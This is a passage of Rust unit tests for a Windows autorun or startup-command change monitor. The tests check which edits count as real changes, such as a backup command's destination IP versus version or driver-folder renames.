    let line = |ip: &str| format!("\"C:\\a.exe\" C:\\backup\\data.zip user@{ip}:/incoming/");
    assert_eq!(reported(&[&line("192.0.2.10"), &line("192.0.2.20")]), [1]);
    assert!(
        reported(&[
            r#""C:\Tools\Agent - 1.2.3.exe""#,
            r#""C:\Tools\Agent - 1.3.0.exe""#,
        ])
        .is_empty()
    );
    assert!(
        reported(&[
            "0\tC:\\Tools\\Agent - 1.2.3.exe\t\t\n",
            "0\tC:\\Tools\\Agent - 1.3.0.exe\t\t\n",
        ])
        .is_empty()
    );
}

#[test]
fn a_driver_update_renaming_its_folder_is_not_a_change() {
    let at = |hash: &str, file: &str| {
        format!(r"\SystemRoot\System32\DriverStore\FileRepository\nvmd.inf_amd64_{hash}\{file}")
    };
    let old = at("0a1b2c3d4e5f6071", "svc.exe");
    let new = at("ffee009988776655", "svc.exe");
    assert!(reported(&[&old, &new]).is_empty());
    assert_eq!(reported(&[&old, &at("ffee009988776655", "other.exe")]), [1]);
}

#[test]
fn one_of_two_places_going_away_and_coming_back_is_not_a_change() {
    let mut book = Book::default();
    let both = [("Agent", Some("a.exe")), ("Agent", Some("b.exe"))];
    assert!(take_commands(&mut book, &both, 1).is_empty());
    assert!(take_commands(&mut book, &[("Agent", Some("a.exe"))], 2).is_empty());
    assert!(take_commands(&mut book, &both, 3).is_empty());
}
